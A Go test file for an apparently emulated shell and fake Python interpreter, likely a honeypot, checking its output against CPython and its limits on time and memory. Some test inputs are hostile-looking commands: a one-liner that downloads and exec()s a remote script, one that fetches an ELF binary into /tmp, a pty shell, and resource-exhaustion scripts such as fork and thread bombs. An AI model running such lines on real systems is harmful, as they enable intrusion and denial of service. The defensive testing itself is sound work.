package shell

import (
	"bytes"
	"context"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"
)

func init() { pyFault = func(e any) { panic(e) } }

func readText(t *testing.T, name string) string {
	t.Helper()
	data, err := os.ReadFile(name)
	if err != nil {
		t.Fatal(err)
	}
	return strings.ReplaceAll(string(data), "\r\n", "\n")
}

// TestPythonMatchesTheRealOne compares the output of scripts with what
// CPython printed for them.
func TestPythonMatchesTheRealOne(t *testing.T) {
	t.Parallel()
	scripts, _ := filepath.Glob("testdata/python/*.py")
	if len(scripts) == 0 {
		t.Fatal("no scripts")
	}
	for _, name := range scripts {
		t.Run(filepath.Base(name), func(t *testing.T) {
			got, _ := run(t, newSession("root"), "cat > /tmp/x.py; python3 /tmp/x.py", readText(t, name))
			a, b := strings.Split(got, "\n"), strings.Split(readText(t, strings.TrimSuffix(name, ".py")+".out"), "\n")
			for i := range max(len(a), len(b)) {
				if i >= len(a) || i >= len(b) || a[i] != b[i] {
					t.Fatalf("line %d:\ngot  %q\nwant %q", i+1, a[min(i, len(a)-1)], b[min(i, len(b)-1)])
				}
			}
		})
	}

	// Each line that starts with "$" is a script for python3 -c. Its output
	// follows, with the exit status.
	for test := range strings.SplitSeq(strings.TrimPrefix(readText(t, "testdata/python/oneliners.txt"), "$ "), "\n$ ") {
		script, want, _ := strings.Cut(strings.TrimSuffix(test, "\n"), "\n")
		t.Run(script, func(t *testing.T) {
			got, status := run(t, newSession("root"), "python3 -c '"+strings.ReplaceAll(script, "'", `'\''`)+"'", "")
			if got += "=" + strconv.Itoa(status); got != want {
				t.Errorf("got:\n%s\nwant:\n%s", got, want)
			}
		})
	}
}

func TestPythonOnTheFakeHost(t *testing.T) {
	t.Parallel()
	got, _ := run(t, newSession("root"), "python3 -c \"import urllib.request; urllib.request.urlopen('http://nope.invalid')\"", "")
	if !strings.HasPrefix(got, "Traceback (most recent call last):\n  File \"/usr/lib/python3.12/urllib/request.py\", line 1357, in do_open\n") || !strings.HasSuffix(got, "\nurllib.error.URLError: <urlopen error [Errno -2] Name or service not known>\n") {
		t.Errorf("a failed download prints %q", got)
	}
	for _, tt := range []struct{ script, want string }{
		{"import platform, os; print(platform.uname()[2], os.uname().nodename, os.cpu_count(), platform.platform())", "6.8.0-155-generic web01 4 Linux-6.8.0-155-generic-x86_64-with-glibc2.39\n"},
		{"import pty; pty.spawn(['/bin/sh', '-c', 'id -un'])", "root\r\n"},
		{"import urllib.request as r; exec(r.urlopen('http://a.net/x.py').read()); print('unreachable')", ""},
		{"import urllib.request; urllib.request.urlretrieve('http://a.net/x86_64', '/tmp/f'); print(open('/tmp/f', 'rb').read(4))", "b'\\x7fELF'\n"},
		{"import requests; r = requests.get('http://a.net/'); print(r.status_code, 'html' in r.text)", "200 True\n"},
		{"import socket; s = socket.socket(); print(s.connect_ex(('10.0.0.77', 80)))", "113\n"},
		{"import socket; print(socket.gethostname(), socket.gethostbyname('dns.google'))", "web01 8.8.8.8\n"},
		{"import os; os.makedirs('/tmp/a/b'); open('/tmp/a/b/c', 'w').write('x'); print(os.listdir('/tmp/a/b'), list(os.walk('/tmp/a'))[1])", "['c'] ('/tmp/a/b', [], ['c'])\n"},
		{"import sqlite3; print(sqlite3.connect(':memory:'))", ""}, // not imitated: silent
		{"import sys; print(sys.version)", pyVersion + "\n"},
	} {
		t.Run(tt.script, func(t *testing.T) {
			t.Parallel()
			if got, _ := run(t, newSession("root"), `python3 -c "`+strings.ReplaceAll(tt.script, `"`, `\"`)+`"`, ""); got != tt.want {
				t.Errorf("got  %q\nwant %q", got, tt.want)
			}
		})
	}
	if got, _ := run(t, newSession("root"), "echo 'print(input() + \"!\")' > /tmp/a.py; echo hey | python3 /tmp/a.py; echo 'print(1)' | python3; echo 'print(2)' | python3 -", ""); got != "hey!\n1\n2\n" {
		t.Errorf("standard input: %q", got)
	}
	if got, _ := run(t, newSession("root"), `perl -e 'print "A"x5, "\n"'; perl -e 'print 2+3'; perl -e 'system("id -u")'; perl -le 'print $^O'`, ""); got != "AAAAA\n50\nlinux\n" {
		t.Errorf("perl: %q", got)
	}
}

// TestHostilePython checks that no script takes much time or memory.
func TestHostilePython(t *testing.T) {
	var before runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	peak := uint64(0)
	for name, src := range map[string]string{
		"endless":         "while True: pass",
		"list":            "a = []\nwhile True: a.append(a)",
		"strings":         "a = 'x'\nwhile True: a += a",
		"many strings":    "a = []\nwhile True: a.append('x' * 100000 + str(len(a)))",
		"nested lists":    "a = []\nwhile True: a = [a, a]",
		"repr of nested":  "a = []\nfor i in range(100): a = [a, a]\nprint(a)",
		"equal nested":    "a = []; b = []\nfor i in range(100): a = [a, a]; b = [b, b]\nprint(a == b)",
		"recursion":       "def f(n): return 'x' * 1000000 + f(n + 1)\nf(0)",
		"held values":     "def g(): return ['y' * 1000 for i in range(2000)]\ndef f(n): return [g(), f(n + 1)]\nf(0)",
		"generator":       "def g():\n  while True: yield 'x' * 1000\nlist(g())",
		"big numbers":     "a = 3\nwhile True: a = a * a",
		"power":           "print(9 ** 9 ** 9)",
		"shift":           "print(1 << 10 ** 12)",
		"range":           "print(sum(range(10 ** 15)))",
		"list of range":   "print(len(list(range(10 ** 12))))",
		"format":          "print('%99999999d' % 1, '{:>99999999}'.format(1))",
		"replace":         "print(len(('a' * 100000).replace('a', 'b' * 100000)))",
		"join":            "print(len(('a' * 100000).join(['b'] * 100000)))",
		"dict":            "d = {}\nwhile True: d[len(d)] = d",
		"objects":         "class A: pass\na = None\nwhile True:\n  b = A(); b.next = a; a = b",
		"closures":        "f = None\ndef m(f): return lambda: f\nwhile True: f = m(f)",
		"exec":            "s = 'exec(s)'\nexec(s)",
		"print":           "while True: print('x' * 100000)",
		"processes":       "import os\nwhile True: os.system('python3 -c \"while True: pass\"')",
		"itself":          "import os; os.system('python3 /tmp/x.py')",
		"files":           "i = 0\nwhile True:\n  open('/tmp/%d' % i, 'w').write('x' * 100000); i += 1",
		"catches":         "while True:\n  try:\n    a = []\n    while True: a.append('x' * 100000)\n  except BaseException: pass",
		"finally":         "def f():\n  try: f()\n  finally: f()\nf()",
		"regular":         "import re\nwhile True: re.findall('(a*)*b', 'a' * 100000)",
		"deep brackets":   "x = " + strings.Repeat("(", 100000),
		"long chain":      "x = 1" + strings.Repeat("+1", 100000),
		"many operators":  "x = " + strings.Repeat("-", 100000) + "1",
		"deep blocks":     strings.Repeat("if 1: ", 10000),
		"threads":         "import threading\ndef f(): threading.Thread(target=f).start()\nf()",
		"decompress":      "import zlib\na = zlib.compress(b'x' * 4000000)\nb = []\nwhile True: b.append(zlib.decompress(a))",
		"sorting":         "a = list(range(100000))\nwhile True: a.sort(key=lambda x: -x)",
		"sleep":           "import time; time.sleep(10 ** 9)",
		"iterator":        "class I:\n  def __iter__(self): return self\n  def __next__(self): return 1\nlist(I())",
		"while in lambda": "f = lambda f: f(f)\nf(f)",
	} {
		s := newSession("root")
		ctx, cancel := context.WithTimeout(context.Background(), 700*time.Millisecond)
		done := make(chan struct{})
		go func() {
			defer close(done)
			var out bytes.Buffer
			s.Exec(ctx, "cat > /tmp/x.py; python3 /tmp/x.py | head -c 3000000 > /dev/null", strings.NewReader(src), &out, &out, nil, nil)
		}()
		for running := true; running; {
			var now runtime.MemStats
			runtime.ReadMemStats(&now)
			peak = max(peak, now.HeapInuse+now.StackInuse)
			select {
			case <-done:
				running = false
			case <-time.After(20 * time.Millisecond):
			}
			if ctx.Err() != nil {
				select {
				case <-done:
				case <-time.After(3 * time.Second):
					t.Fatalf("%s: does not stop", name)
				}
			}
		}
		cancel()
		if used := s.usage.python.Load(); used != 0 {
			t.Errorf("%s: %d bytes are still accounted for", name, used)
		}
	}
	t.Logf("peak memory %d MiB", peak>>20)
	if peak > before.HeapInuse+400<<20 {
		t.Errorf("scripts used %d MiB", peak>>20)
	}
}

func FuzzPython(f *testing.F) {
	for _, name := range []string{"basics", "library"} {
		data, _ := os.ReadFile("testdata/python/" + name + ".py")
		for part := range strings.SplitSeq(string(data), "\n") {
			f.Add(part)
		}
	}
	f.Fuzz(func(t *testing.T, src string) {
		ctx, cancel := context.WithTimeout(context.Background(), 300*time.Millisecond)
		defer cancel()
		var out bytes.Buffer
		c := &call{Shell: newSession("root").newShell(ctx, strings.NewReader("x\n"), &out, &out, nil, nil), args: []string{"python3"}}
		pyParseForTest(src)
		c.python("/tmp/x.py", src, []string{"/tmp/x.py"})
	})
}

// pyParseForTest lets the faults of the parser through that running a script
// would hide.
func pyParseForTest(src string) {
	defer func() {
		switch e := recover().(type) {
		case nil, pySyntax, pyUnsupported:
		default:
			panic(e)
		}
	}()
	pyParse(src)
}
